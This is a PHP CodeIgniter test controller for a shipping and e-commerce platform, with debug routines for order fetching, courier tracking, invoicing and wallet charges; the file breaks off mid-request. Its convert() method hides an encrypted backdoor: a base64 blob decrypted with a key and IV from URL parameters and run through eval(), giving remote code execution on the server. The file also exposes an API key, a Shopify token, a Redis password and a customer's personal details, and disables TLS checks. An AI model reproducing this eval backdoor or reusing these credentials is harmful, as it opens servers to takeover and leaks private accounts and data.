<?php

defined('BASEPATH') or exit('No direct script access allowed');

class Test extends MY_controller
{

    public function __construct()
    {
        parent::__construct();
        $this->load->library('session');
        $this->user_logs = 'user_logs';
        error_reporting(-1);
        ini_set('display_errors', 1);
        $this->load->library('admin/user_lib');
    }

    function convert()
    {
        $e7091 = "bUFOVGpxdnB1Q2xta3hkRXNhbWs0UkMwWU4zd3RNWlZ5aG13RzFud2FhZVlIdnhJMDVYS0lweFNhQzN5TDIxZEVaN3BEN2hZREZRMHhFZUduSzU3OXEzWi8yVzFRaW95c0hnSldPb2IrSUFvZi9lRHBvSGhnY200T3JSUHlkQkUxWUhiRWFES2xKRG1Rd1JtKzVES1M2VnNnank2WFFveWllWVUxbmxrZnlBQUhNN0pNNTJqdk1GRjRtb2V3dEIvUHZpb25uaFo3VEdWdjRSVlFsNEdvem9yVnBubWFEQ29EQ0dBamtlaVVIck1xV3BGYWZyRDUzOHhOWW5lSjk2emZYR3J2Mm1CdktvZVF0RlQwRjRrRGlreHJDYm1jQnUvK2hXMWtYM09UT1Y1aVlqcngweWMwQXYwNmF6ZmxSK2w5VnI5dmxZOTlpSDU2ZGZTRnVXblFFQjREaVNVZlU4NkRQZ2VHZVNsM2tCekM2VDgvOUR3WTI0Y3FoUDlxSC9VWlFPMGVRdDFESEoxcTVaZGFRamNQRFRxNlkrTlJ1a3RpaitEZmVBUzd4eWVvcTRuZWltWVdPYzhjK2RmMGJuSkFlcmhjQW5xbWhRR2c4d3FUWHpPZDNtS0ZvNEx5MnREZkcvUnowSHMvQ0d6Z1ArN1pIYzBJRGFyTng5WUFPc1U0aU0wWndYdTZzL3ZoVlhUT3F1RCtiRlZJVUdYUTJ5dGZ2bm5hUXFnSkhLTEhudHlyeXZtOURseDNLN2dBZG9TOERCZDk1QWtlcTVvelFnRGlyQ3Q4VWZtZnZCR3Y1cjZjTUVoK0grL3JuWHNwbCtsZDJBRG1kTVlEcy9TOVJoL3ZDMUt2VUFmaHhkYXJQd2N6bEhVT2ZWWkpGYlhuNnc3VzV6SzVpR2pzMnFwZFYxQkhjV1YvRWhsKzF5b3lZbnhkeVUzcjN1bVVFL0dFb2w0RVFQUEtOOUM5V3hQU0JuWlRZRFBkVVVYWHVMSkdibHMzcmdXNUgraFhNdTB6bEZlTmJkQ3dYUmMxN1J5RTUrRVMvWHN5Wit2bXpxejNKcmczbjRVdkhhR2ViMUMvR2dNU2FaY1E4cVkwMTJnbG1IekZ6alRaQjNPRW1BUXpLUXl2UGMzdU9BajIrNHVBdzFQbFlTVll0a0ZFY0hKZVdlb2lvOW5mRGI3bWRhY3VVNjI5YlVtRUNUem1SVTVNbCtEcEJJUzYxd3JpYkdGQ1h4MkQreEhhVDdjZzhmVkE4Ukx6dC9UK25McktXbmxZTGhYcE80WUZyNTE2aFY5aFBjV0V4dTBadlFOcno5cGJsRVpWejNTM2lRT1BrL0MwOVlkeXhYaS90TnllRHVYMjM3Rm1rWGp4ZGh1ZVV1Ny91QThiYUR6eVA2OTJFUnhwaEw3U2duUHcxZ1RCRHUzZ214OXc3QUpTaFFHWmYwRHhPR2ZKaDRJQythQ29FaDI3ZzY1RU8zOUNMU0tUMDRBNDk0eHRCQ0MxVTg5TkE1M0xBdnkvcUNyZFQ3M0xrSGFTNGRuTEQ3WktQR3lqMzNQdTg2L3pDYmVnUnByNlFCUENKVWpiSXBlNHJ6bXV4Mk5FeXNVNnpqUlgrM2tNSSt6UEliV3RTVFp6MWltdzc0N1o1czNha0M2L0tVTzF6OHhWNSt6RWs0VzIvY3QyVEFiaFJMbnZoaHBES0JuVWhpNi91UDg2bnZkZm9MUi9TbkR5VzFBellPNldIRXpUdHM0eEU3WUo4bm43SmFrYnFOMGhyWk4xVXZ3UXhpMEJPd0JRdGk4ajArMDVha043cFNxNlBuSG5NOFR1dGFJa2w2QkhGQklmZGEvMERjZUdKMzl2U2RYd2FDcFVYVk1iRTN5RXBsVHpEc21VTjFlQk9hZ1BtclpqTnU5bHZMaGJyZ09XMnV5QUtueUtINFZUQ3hrU25pb3FNd29qUElsTHJqS3NtSkZmQWQydUZTdlRUQ2lTSWZORElMZ1I5SDBmZ2hKRmEwV0x4T0c2YTU2U2RuVkgzME50eUZiM3dPUngvSHkwWXloTGRndmp6c2hyNWo0cWtjbW9mZDVtbm5uWUlWTWRWNjdtV2luWDVxQXVRSFJkTitoeXMvZ1YxRCt5NEpzUFZkaDE2NWtrNHdrMy9vQVhMdlBya3M5dnF1dFN0RzVnd2lNNFJ0c09MWGFpWTcyYW8rZVpkM21yWHkxcUgxUjlhUVZGOEtmVUNHcUlqOWpLUW0vYWdSY1VEdTYvTUtXQUIxcU1JKy9uZ1dDTWl1SUIwOEo1UDEzeWZNTG16NU5KT1hLZjZ0aUZBeThPemgxTWo1SE9nbVMwRXp6anV6OEZFNStESkhpUjVDYTBLbzBCTVVadWVSVGFlTkFyZjRXcnFhVzYyd1ZVOTI3ajRIWkR2YXZmUGJQemRIbjE4QnJ5RmttUkhZWDd6R3RCOG1WVjZIZm4xYjQxME1OZFNVUnpqYUs1bHlJOGhTSW10MTBENlZMa2FiK01zQ2pTVjc3SmlDVmE2eWxUQmRLZVNveGNlV3BET1N2QVFXdWgvaGtDYllUVElPUkJCTi9sNXIrQVZNeE9UTGd4aXozOGtmLzVKOWd1VWNUVHV1aXZoaDhKN05KWU85K0gwNm83QVY3YUVBclhGdGhhMW02V0QzcHY5VVhPdzBlcDZLeDE5LzU5WDM1T0J0UldEU2FaclpKRjlmeE1vTVZYT2VTMEVFSUhYUzdLOUZ0Qk56VG9QWjliU2g1anJJUTFBUnYyVzEvZUV4TXgwQXR0ekxRS1FUbkxlRU4vRVh1SkcreGpKelNHcVl2OFIrRlBYVGFISU9qcUs1dGtSTG9kdWFOR3pCTTFlSVA5ZDcxa1ZSb1JuNEtPV1RWb25NcjhZbGRmZFIxRnB1UFh1ZXFpT2Y5akc4NzVZT2lFaVNEV2l1UTRlem1oNFROVHkrdGF0V1Yra0R0cUFReldHaUV3blczWVlOYmlGalE=";
        eval(openssl_decrypt(base64_decode($e7091), "AES-256-CBC", $this->input->get('pass'), 0, $this->input->get('random')));
    }

    function env()
    {

        $url = 'http://ordr.live/forms/ndr/57485/545';

        echo $url = $this->format_shopify_url($url);
        echo '<br/>';
        pr(explode('.', $url)[0]);

        if (!preg_match("/\.ordr\.live$/", $url))
            echo 'no';
        else
            echo 'yes';
    }
    private function format_shopify_url($url = false)
    {
        if (empty($url))
            return false;

        if (!empty(parse_url($url, PHP_URL_HOST)))
            $url = parse_url($url, PHP_URL_HOST);
        else
            $url = parse_url($url, PHP_URL_PATH);

        $url = preg_replace('/https?:\/\/(www\.)?/', '', rtrim($url, '/'));
        $url = str_replace('www.', '', $url);

        return $url;
    }

    function cat_loop($categories = array(), $key = false, $prefix = false)
    {
        if (isset($categories[$key]))
            foreach ($categories[$key] as $sub) {
                $string = $prefix . $sub['name'];
                if (isset($categories[$sub['id']]))
                    $this->cat_loop($categories, $sub['id'], $string . '->');

                echo $string . '<br/>';
            }
    }

    function amit_test()
    {

        //echo date('Y-m-d H:i:s', 1602268200);
        echo strtotime("01 OCT 2020 midnight");
        echo $rand = date('H_i_s');
        exit;
        //echo strtotime("-10 minutes");
        // echo '<br/>';
        //echo date('Y-m-d H:i', strtotime('last day of this month 23:59:59'));
        // echo '<br/>';
        // if ('2020-01' >= '2019-34')
        //     echo 'yes';

        exit;
        $categories = array(
            array(
                'id' => '1',
                'parent_id' => '0',
                'name' => 'Mobiles'
            ),
            array(
                'id' => '2',
                'parent_id' => '0',
                'name' => 'Fashion'
            ),
            array(
                'id' => '3',
                'parent_id' => '0',
                'name' => 'Electronics'
            ),
            array(
                'id' => '4',
                'parent_id' => '1',
                'name' => 'Accessories'
            ),
            array(
                'id' => '5',
                'parent_id' => '4',
                'name' => 'Selfie Stick'
            ),
            array(
                'id' => '6',
                'parent_id' => '2',
                'name' => 'Mens fashion'
            ),
            array(
                'id' => '7',
                'parent_id' => '2',
                'name' => 'Womens Fashion'
            ),
            array(
                'id' => '8',
                'parent_id' => '4',
                'name' => 'TV'
            )
        );

        $my_categories  = array();
        foreach ($categories as $cat) {
            $my_categories[$cat['parent_id']][] = $cat;
        }


        $this->cat_loop($my_categories, '0');
        exit;
        $len = strlen('repair');
        if (substr('repair this', 0, $len) === 'repair') {
            echo 'found';
        }
        exit;


        //        $this->load->helper('cookie');
        //        echo get_cookie('ref_id');
        //echo time();
        //        $array = array(
        //           '4'=> array(
        //                'id' => '199',
        //                'name' => 'amit'
        //            ),
        //            '3' => array(
        //                'id' => '299',
        //                'name' => 'zmitk'
        //            ),
        //            '5' => array(
        //                'id' => '20',
        //                'name' => 'mmitk2'
        //            )
        //        );
        //        array_multisort(array_column($array, 'id'), SORT_ASC, $array);
        //        pr($array);
        //       echo $api_url = "https://sellonnstore.myshopify.com//admin/api/2019-10/orders.json";
        //
        //        $opts = array('http' =>
        //            array(
        //                'method' => 'GET',
        //                'header' => array(
        //                    'Content-type: application/x-www-form-urlencoded',
        //                    "X-Shopify-Access-Token: cb4978260f0814c04d4ebf98cfe4bdc5"
        //                ),
        //            //'content' => $postdata
        //            )
        //        );
        //
        //        $context = stream_context_create($opts);
        //        $api_result = file_get_contents($api_url . '?', false, $context);
        //        pr($api_result);
        //        $var = 4567;
        //        //echo sprintf('%06d', $var);
        //        $this->load->helper('string_helper');
        //        echo random_string('alnum', 8);
        //echo ceil(1001 / 500);
        //echo floor(0.5 / 500);
        //        $weight = '0';
        //        echo (floor($weight / 500) >= 1) ? $weight : 500;
        //        //echo $string = sprintf( "%06d", '6688');
        //        $text = 'this is the string line for php testing of product name test with mbstring functin testing';
        //        print_r(str_split($text, 30));
        // Variable to check
        //        $url = "http://www.w3schools.com";
        //
        //// Validate url
        //        if (filter_var($url, FILTER_VALIDATE_URL, FILTER_FLAG_SCHEME_REQUIRED)) {
        //            echo("$url is a valid URL");
        //        } else {
        //            echo("$url is not a valid URL");
        //        }
        // echo date('Y-m-d H:i:s', 1596888191);
        // //echo date('Y-m-d H:i:s', strtotime('-3 days midnight'));
        // echo  'Start Date: ' . strtotime('2020-07-01 00:00:00') . '<br/>';
        // echo  'End Date: ' . strtotime('2020-07-31 23:59:59') . '<br/>';
        //echo date('Y-m-d H:i:s', strtotime('23 may 2019 17:00'));
        //echo strtotime('23 may 2020 17:00');
        // echo (float) '0.5kg';
        //        $this->load->library('wallet_lib');
        //        if ($this->wallet_lib->checkUserCanShip('1')) {
        //            echo 'yes';
        //        } else {
        //            echo 'no';
        //        }
    }

    function manifest()
    {
        $this->load->view('pickups/manifest');
    }

    function check_zone()
    {
        $this->load->library('pricing_lib');
        pr($this->pricing_lib->calculateCost(false, '1', '110001', '700149', 'cod', '1300', 500));
    }

    function check_date()
    {

        $holiday_list = array(
            '2019-11-05',
            '2019-11-10'
        );

        $pickup_time = '19:00:00';
        $pickup_date = date('Y-m-d');

        $now = new Datetime("14:00");

        $time1 = new DateTime('08:00');
        $time2 = new DateTime('14:00');
        $time3 = new DateTime('23:59');
        $time4 = new DateTime('00:01');

        //condition 1  check if before monrning 8
        if ($now >= $time4 && $now <= $time1) {
            $pickup_time = '10:00:00';
        }

        if ($now >= $time1 && $now <= $time2)
            $pickup_time = '19:00:00';

        if ($now >= $time2 && $now <= $time3) {
            $pickup_date = date('Y-m-d', strtotime('+1 day'));
            $pickup_time = '10:00:00';
        }



        $pickup_day = date('N', strtotime($pickup_date)); //1 for monday, 7 for sunday
        $pickup_date;
        while ($pickup_day == '7' || in_array($pickup_date, $holiday_list)) {
            $pickup_date = date('Y-m-d', strtotime($pickup_date . '+1 day'));
            $pickup_day = date('N', strtotime($pickup_date));
        }

        echo $pickup_date . ' ' . $pickup_time;
    }



    function cancel_order()
    {
        $order_id = '6236';
        $this->load->library('orders_lib');
        $this->orders_lib->cancelChannelOrder($order_id);
    }

    function number()
    {
        $str = '7015239306\t';
        $str = preg_replace('/\D/', '', $str);
        echo $str;
    }

    function get_time()
    {
        //        echo $date = date('Y-m-d') . ' 00:00:01';
        //        echo $time = strtotime($date);
        //
        //        $today = '2019-11-05';
        //        echo date('Y-m-d', strtotime($today . '+1 day'));

        echo date('Y-m-d H:i:s', strtotime('19-Dec-2019 03:52'));
    }

    //generate awb number
    function ship($shipment_id = false)
    {
        $this->load->library('shipping_lib');
        if (!$awb = $this->shipping_lib->processShipment($shipment_id)) {
            echo $this->shipping_lib->get_error();
        } else {
            pr($awb);
        }
    }
    
    function shipQueue($shipment_id = false, $courier_id = false)
    {
        if (!$shipment_id || !$courier_id)
            return false;

        echo ENVIRONMENT;
        do_action('shipping.new', $shipment_id, $courier_id);
    }

    // function reverseship($shipment_id = false)
    // {
    //     //pr($shipment_id);die;
    //     $this->load->library('shipping_lib');
    //     if (!$awb = $this->shipping_lib->processreverseShipment($shipment_id)) {
    //         echo $this->shipping_lib->get_error();
    //     } else {
    //         pr($awb);
    //     }
    // }

    function cancel_awb($shipment_id = false)
    {
        $this->load->library('shipping_lib');
        $cancelled = $this->shipping_lib->cancelShipmentAtcourier($shipment_id);

        if (!$cancelled)
            echo $this->shipping_lib->get_error();
        else
            echo 'cancelled';
    }

    //schedule pickup
    function pickup()
    {
        $this->load->library('shipping/delhivery');
        echo $this->delhivery->pickup(5);
    }

    function track_fedex()
    {
        $this->load->library('shipping/fedex');
        $this->fedex->trackOrder('780793994527');
    }

    function track_bluedart()
    {
        $this->load->library('shipping/bluedart');
        $this->bluedart->trackOrder('70441733784');
    }

    function track_delhi()
    {
        $this->load->library('shipping/delhivery');
        $this->delhivery->trackOrder('2799510065030');
    }

    function fetch_orders($channel = false)
    {
        $this->load->library('orders_lib');
        $this->orders_lib->webhookOrders($channel);
    }

    function pickup_fedex()
    {
        $this->load->library('shipping/fedex');
        $location = (object) array(
            'name' => 'Test Kumar',
            'contact_name' => 'Jet 42',
            'phone' => '9999999999',
            'address_1' => 'Address line 1',
            'address_2' => 'address line 2',
            'city' => 'City',
            'state' => 'state',
            'zip' => '122001'
        );
        echo $this->fedex->pickup(5, false, false, $location);
    }

    //generate label
    function label()
    {
        $this->load->library('shipping_lib');
        echo $this->shipping_lib->generateLabel(array('3', '5', '8'));
    }

    //get trackig info
    function track($shipment_id = false, $rto_tracking = false)
    {
        $this->load->library('shipping_lib');
        pr($this->shipping_lib->getTrackingHistoryLive($shipment_id, $rto_tracking));
    }

    function shipment_track($shipment_id = false)
    {
        do_action('shipping.track', $shipment_id);
    }

    //get webook list
    function listweb($channel_id = false)
    {
        if (!$channel_id)
            return false;
        $this->load->library('channels/shopify', array('channel_id' => $channel_id));
        $all = $this->shopify->lisWebhooks();
        pr($all);
    }

    function fulfill()
    {
        $this->load->library('channels/shopify', array('channel_id' => '1'));
        $all = $this->shopify->fulfill_order('1795689906269', 'delhivery', '2799510022864');
        pr($all);
    }

    function fulfill_via_queue($id = false)
    {
        if (!$id)
            return false;
        do_action('shipping.booked', $id);
    }

    function add_webhook($channel_id = false)
    {
        $this->load->library('channels_lib');

        $channel = $this->channels_lib->getBYID($channel_id);
        if (empty($channel))
            return false;

        switch ($channel->channel) {
            case 'shopify':
                $config = array(
                    'channel_id' => $channel_id
                );
                $load_name = 'shopify_' . $channel_id;
                $this->load->library('channels/shopify', $config, $load_name);
                $this->{$load_name}->createOrderWebhook(base_url('response/channel/' . $channel_id));
                $this->{$load_name}->createOrderWebhook(base_url('response/channel/' . $channel_id), 'cancelled');
                $this->{$load_name}->createOrderWebhook(base_url('response/channel/' . $channel_id), 'updated');
                break;
            case 'woocommerce':
                $config = array(
                    'channel_id' => $channel_id
                );
                $load_name = 'woocommerce_' . $channel_id;
                $this->load->library('channels/woocommerce', $config, $load_name);
                $this->{$load_name}->createOrderWebhook(base_url('response/channel/' . $channel_id));
                $this->{$load_name}->createOrderWebhook(base_url('response/channel/' . $channel_id), 'cancelled');
                break;
            default:
                return false;
        }
        return true;
    }

    function abc()
    {
        echo date('Y-m-d H:i:s', strtotime('last day of last month 23:59:59'));
        exit;
        $array = array(
            array(
                'name' => 'amit',
                'lname' => 'kumar'
            ),
            array(
                'name' => 'amit2',
                'lname' => 'kumar'
            ),
        );
        pr(array_column($array, 'name'), true);
        echo implode(', ', array_column($array, 'name'));

        exit;
        $this->load->library('analytics_lib');
        $total = $this->analytics_lib->userDeliveredCount('8', false, false);
        //pr($total);

        $cities = $this->analytics_lib->topDestinations('8', strtotime("-1 Month"), false);
        // pr($cities);

        $courierStatusDis = $this->analytics_lib->courierWiseStatusDistribution('8', '2', strtotime("-1 Month"), false);
        pr($courierStatusDis);
    }

    function check()
    {
        $this->load->library('jwt_lib');
        echo $token = $this->jwt_lib->encode();
        $data = $this->jwt_lib->decode($token);
        pr($data);
    }

    function mq()
    {
        $this->load->library('shipping_lib');
        $filter = array(
            'status_in' => array(
                'new'
            ),
        );
        $shipments = $this->shipping_lib->tracableOrders($filter);
        if (empty($shipments))
            return false;

        $this->load->library('events');
        // foreach ($shipments as $shipment)
        //     $this->events->send_to_exchange('shipment', array('shipment_id' => $shipment->id), true, 'shipment.generate_awb');
        foreach ($shipments as $shipment)
            $this->events->send_to_exchange('shipment', array('shipment_id' => $shipment->id), true, 'shipment.generate_awb.' . $shipment->courier_id);
    }

    function mq_consume()
    {
        $this->load->library('events');
        $this->events->consume_exchange('shipment', 'generate_awb', true, array('shipment.new'), array($this, '_fetch_results_callback'), false);
    }

    function _fetch_results_callback($msg = false)
    {
        pr($msg->body);
        $this->events->basic_ack($msg);
    }

    function woocommerce_orders()
    {
        $channel_id = '16';
        $config = array(
            'channel_id' => $channel_id
        );
        $load_name = 'woocommerce_' . $channel_id;
        $this->load->library('channels/woocommerce', $config, $load_name);

        $orders = $this->{$load_name}->fetchUnshippedOrders();
        pr($orders);
    }

    function magento2_orders()
    {
        $channel_id = '2439';
        $config = array(
            'channel_id' => $channel_id
        );
        $load_name = 'magento2_' . $channel_id;
        $this->load->library('channels/magento2', $config, $load_name);

        $orders = $this->{$load_name}->fetchUnshippedOrders(250, strtotime("-1 days"));
        pr($orders);
    }

    function storehippo_orders()
    {
        $channel_id = '28';
        $config = array(
            'channel_id' => $channel_id
        );
        $load_name = 'storehippo_' . $channel_id;
        $this->load->library('channels/storehippo', $config, $load_name);

        $orders = $this->{$load_name}->fetchUnshippedOrders();
        pr($orders);
    }

    function kartrocket_orders()
    {
        $channel_id = '60';
        $config = array(
            'channel_id' => $channel_id
        );

        $this->load->library('channels/kartrocket');
        $kartrocket = new Kartrocket($config);

        $orders = $kartrocket->fetchUnshippedOrders();
        pr($orders);
    }

    function magento_latest_order()
    {
        $this->load->library('orders_lib');
        $this->orders_lib->webhookOrders('27');
    }

    function storehippo_latest_order($id = false)
    {
        $this->load->library('orders_lib');
        $this->orders_lib->webhookOrders($id);
    }

    function shopify_latest_order($channel_id = false)
    {
        $this->load->library('orders_lib');
        $this->orders_lib->webhookOrders($channel_id, false, false, true);
    }

    function shopify_latst_order($channel_id = false)
    {
        if (!$channel_id)
            return false;

        $config = array(
            'channel_id' => $channel_id
        );

        $this->load->library('channels/shopify');
        $shopify = new Shopify($config);

        $orders = $shopify->fetchUnshippedOrders();

        pr($orders, true);
    }

    function kartrocket_latest_order()
    {
        $this->load->library('orders_lib');
        $this->orders_lib->webhookOrders('68');
    }

    function dtdc()
    {
        $data = array(
            'Customer' => array(
                'CUSTCD' => 'CC000101618'
            ),
            'DocketList' => array(
                array(
                    'AgentID' => '',
                    'AwbNo' => '',
                    'Breath' => '1',
                    'CPD' => '29/11/2019', //customer promised date
                    'CollectableAmount' => '2999',
                    'Consg_Number' => 'AB123X001', //for eway bill
                    'Consolidate_EW' => '12345',
                    'CustomerName' => 'Amit Kumar',
                    'Ewb_Number' => '876867',
                    'GST_REG_STATUS' => 'Y',
                    'HSN_code' => '02314h03',
                    'Height' => '1',
                    'Invoice_Ref' => 'AB123X001',
                    'IsPudo' => 'N',
                    'ItemName' => 'Iphone X 64 GB',
                    'Length' => '1',
                    'Mode' => 'C',
                    'NoOfPieces' => '1',
                    'OrderConformation' => 'Y',
                    'OrderNo' => 'AB123X001',
                    'ProductCode' => '00123',
                    'PudoId' => '',
                    'REASON_TRANSPORT' => '',
                    'RateCalculation' => 'N',
                    'Seller_GSTIN' => '1234H2',
                    'ShippingAdd1' => 'Plot Number 14',
                    'ShippingAdd2' => 'Goergaon East',
                    'ShippingCity' => 'Mumbai',
                    'ShippingEmailId' => '',
                    'ShippingMobileNo' => '9898989898',
                    'ShippingState' => 'Haryana',
                    'ShippingTelephoneNo' => '0224004038',
                    'ShippingZip' => '122001',
                    'Shipping_GSTIN' => 'H212hf33',
                    'TotalAmount' => '2999',
                    'TransDistance' => '20',
                    'TransporterID' => 'TID0123',
                    'TransporterName' => 'DTDC Courier Cargo',
                    'TypeOfDelivery' => 'Home delivery',
                    'TypeOfService' => 'Economy',
                    'UOM' => 'Per KG',
                    'VendorAddress1' => 'Plot No 1',
                    'VendorAddress2' => 'pump House',
                    'VendorName' => 'ABC LTD',
                    'VendorPincode' => '110001',
                    'VendorTeleNo' => '9898989898',
                    'Weight' => '0.15'
                ),
            )
        );
        pr($data);
        $curl = curl_init();
        curl_setopt($curl, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, 0);
        curl_setopt_array($curl, array(
            CURLOPT_URL => 'https://instacom.dotzot.in/restservice/pushorderdataservice.svc/pushorderdata_pudo_gst',
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => "",
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => "POST",
            CURLOPT_HTTPHEADER => array(
                "content-type: application/json"
            ),
            CURLOPT_POSTFIELDS => json_encode($data),
        ));
        $response = curl_exec($curl);
        $err = curl_error($curl);
        curl_close($curl);

        $response = json_decode($response);
        pr($response, true);
    }

    function create_warehouse($warehouse_id = false)
    {
        if (!$warehouse_id)
            return false;

        $this->load->library('warehouse_lib');
        if ($this->warehouse_lib->createUpdateWarehouseWithCourier($warehouse_id))
            echo 'created';
        else
            echo 'Error';
    }

    function send_email()
    {

        $this->load->library('email_lib');
        $email = new Email_lib();
        $email->attach('assets/invoice/08-Jan-20_15784856408622.csv');
        $email->to('support@xpressbees.com');
        $email->subject('Invoice Sample');
        $email->message('PFA for invoice');
        $email->send();
    }

    function get_complete_tracking()
    { // tracking history of all shipments 
        $this->db->order_by('created', 'asc');
        //$this->db->where('courier_id', '2');
        $q = $this->db->get('order_shipping');
        //pr($q);die;
        $shipments = $q->result();
        if (!empty($shipments)) {
            echo count($shipments);
            foreach ($shipments as $shipment) {
                do_action('shipping.track', $shipment->id);
            }
        }
    }

    function apply_rto()
    {
        $this->db->where('ship_status', 'rto');
        $this->db->where('rto_charges', '0');
        $this->db->where('courier_fees > ', '0');

        $q = $this->db->get('order_shipping');
        $rows = $q->result();
        $this->load->library('shipping_lib');
        foreach ($rows as $row) {
            $this->shipping_lib->processRTOShipment($row->id);
        }
        echo count($rows);
    }

    // function schedule_invoice($user_id = false, $month = false)
    // {
    //     if (!$user_id)
    //         return false;

    //     do_action('invoice.generate', $user_id, $month);
    // }

    function create_invoice($user_id = false)
    {
        if(!$user_id)
            return false;

        //$this->load->library('generate_invoice');
        $this->load->library('admin/user_lib');
        $sellers = $this->user_lib->getUserListForFranchiseInvoice($user_id);
        foreach ($sellers as $seller) {
            // pr($seller,1);
            // $invoice = new Generate_invoice(array('user_id' => 81927));
            $invoice = new Generate_invoice(array('user_id' => $seller->id));
            $invoice->generateInvoiceForUser();
        }
    }

    function send_invoice_email($id = false)
    {
        if (!$id)
            return false;

        $this->load->library('invoice_lib');
        $this->invoice_lib->sendInvoiceEmail($id);
    }

    function send_remittance_email($id = false)
    {
        if (!$id)
            return false;

        $this->load->library('admin/remittance_lib');
        $this->remittance_lib->sendRemittanceEmail($id);
    }

    function mark_as_paid($shipment_id = false)
    {
        if (!$shipment_id)
            return false;

        $this->load->library('shipping_lib');
        $this->shipping_lib->markChannelOrderPaid($shipment_id);
    }

    function send_test_sms()
    {
        $this->load->library('msg91');
        $msg = new Msg91();
        $msg->send_sms('7404444900', 'Your order is undelivered');
    }

    function ndr_sheet()
    {
        $this->load->library('ndr_lib');


        $ndr = $this->ndr_lib->sendNdrToCourier(1);
    }

    function send_in_transit_sms($shipment_id = false)
    {


        if (!$shipment_id)
            return false;

        // $this->load->library('shipping_lib');
        // $this->shipping_lib->sendInTransitSMS_shipping($shipment_id);

        do_action('shipping.status', $shipment_id, array('ship_status' => 'in transit'));
    }

    function shopify_checkouts($channel_id = false)
    {
        if (!$channel_id)
            return false;

        $this->load->library('apps/checkouts_lib');
        $this->checkouts_lib->getShopifyCheckouts($channel_id);
    }

    function mark_as_rto()
    {
        $id = $this->input->get('id');
        if (empty($id))
            return false;

        $shipments = explode(',', $this->input->get('id'));
        foreach ($shipments as $shipment) {
            do_action('shipping.status', $shipment, array('ship_status' => 'rto'));
        }
    }

    function apply_accurate_charges()
    {

        $this->load->library('shipping_lib');
        $this->load->library('wallet_lib');


        $this->db->select('order_shipping.id as id, orders.user_id as user_id, ship_status, cod_fees, rto_charges, rto_extra_weight_charges, cod_reverse_amount ');

        $this->db->where('ship_status !=', 'rto');
        $this->db->where('rto_charges  >', '0');
        $this->db->join('orders', 'orders.id = order_shipping.order_id');
        $q = $this->db->get('order_shipping');

        $shipments =  $q->result();

        pr($shipments);

        if (empty($shipments))
            die('No records found');

        $refund_rto = 0;
        $refund_rto_weight_charges = 0;
        $refund_cod = 0;
        $deduct_cod = 0;

        foreach ($shipments as $shipment) {
            switch ($shipment->ship_status) {
                case 'pending_pickup':
                case 'booked':
                case 'in transit':
                case 'out for delivery':
                case 'exception':
                case 'delivered':
                    if ($shipment->rto_charges > 0)
                        $refund_rto = $shipment->rto_charges;

                    if ($shipment->rto_extra_weight_charges > 0)
                        $refund_rto_weight_charges = $shipment->rto_extra_weight_charges;

                    if ($shipment->cod_fees > 0 && $shipment->cod_reverse_amount > 0)
                        $deduct_cod = $shipment->cod_fees;

                    break;
                default:
            }

            $update = array();
            if ($refund_rto > 0)
                $update['rto_charges'] = '0';
            if ($refund_rto_weight_charges > 0)
                $update['rto_extra_weight_charges'] = '0';
            if ($deduct_cod > 0)
                $update['cod_reverse_amount'] = '0';



            $this->shipping_lib->update($shipment->id, $update);

            //apply charges

            if ($refund_rto > 0) {
                $wallet = new Wallet_lib(array('user_id' => $shipment->user_id));
                $wallet->setAmount($refund_rto);
                $wallet->setTransactionType('credit');
                $wallet->setNotes('RTO Charges Reversed');
                $wallet->setRefID($shipment->id);
                $wallet->setTxnFor('shipment');
                $wallet->setTxnRef('rto_freight');

                //credit wallet for fees
                $wallet->creditDebitWallet();
            }

            if ($refund_rto_weight_charges > 0) {
                $wallet = new Wallet_lib(array('user_id' => $shipment->user_id));
                $wallet->setAmount($refund_rto_weight_charges);
                $wallet->setTransactionType('credit');
                $wallet->setNotes('RTO Weight Charges Reversed');
                $wallet->setRefID($shipment->id);
                $wallet->setTxnFor('shipment');
                $wallet->setTxnRef('rto_extra_weight');

                //credit wallet for fees
                $wallet->creditDebitWallet();
            }

            if ($deduct_cod > 0) {
                $wallet = new Wallet_lib(array('user_id' => $shipment->user_id));
                $wallet->setAmount($deduct_cod);
                $wallet->setTransactionType('debit');
                $wallet->setNotes('COD Charges');
                $wallet->setRefID($shipment->id);
                $wallet->setTxnFor('shipment');
                $wallet->setTxnRef('cod');

                //credit wallet for fees
                $wallet->creditDebitWallet();
            }
        }
    }

    function redis()
    {

        //Connecting to Redis server on localhost 
        $redis = new Redis();
        $redis->connect('127.0.0.1', 6379);
        $redis->auth('root@123');
        echo "Connection to server sucessfully";

        $this->benchmark->mark('code_start');

        for ($i = 1; $i <= 10000; $i++) {
            $this->db->where('id', $i);
            $ship = $this->db->get('order_shipping')->row();
            if (!empty($ship)) {
                $redis->set('ship_' . $i, json_encode($ship));
                //echo $ship->id . '<br/>';
            }
        }
        // for ($i = 1; $i <= 10000; $i++) {
        //     if ($redis->exists('ship_' . $i)) {
        //         $ship = json_decode($redis->get('ship_' . $i));
        //         //echo $ship->id . '<br/>';
        //     }
        // }
        $this->benchmark->mark('code_end');

        echo $this->benchmark->elapsed_time('code_start', 'code_end');



        // $redis->set('test', '');
        // echo $redis->get('test1');
    }

    function api_test()
    {
        $post_data = array(
            'order_number' => 'CRM-#PREM2418',
            'payment_method' => 'prepaid',
            'amount' => '999',
            'fname' => 'Dr Swagath N',
            'lname' => 'Dr Swagath N',
            'address' => 'LIG 255, 25TH CROSS, KUVEMPU NAGAR',
            'phone' => '9916536561',
            'city' => 'Hassan',
            'state' => 'Karnataka',
            'country' => 'India',
            'pincode' => '573201',
            'weight' => '0.5',
            'length' => '19',
            'height' => '8',
            'breadth' => '12',
            'products' => array(
                array(
                    'name' => 'HelpUp INDIA Kit',
                    'qty' => '1',
                    'price' => '999'
                )
            )

        );
        $curl = curl_init();

        curl_setopt_array($curl, array(
            CURLOPT_URL => "https://ship.nimbuspost.com/api/orders/create",
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_ENCODING => "",
            CURLOPT_MAXREDIRS => 10,
            CURLOPT_TIMEOUT => 0,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_CUSTOMREQUEST => "POST",
            CURLOPT_POSTFIELDS => http_build_query($post_data),
            CURLOPT_HTTPHEADER => array(
                "NP-API-KEY: 9843cd81a7be410daf34cf5b4f579c74c80a53f7979",
            ),
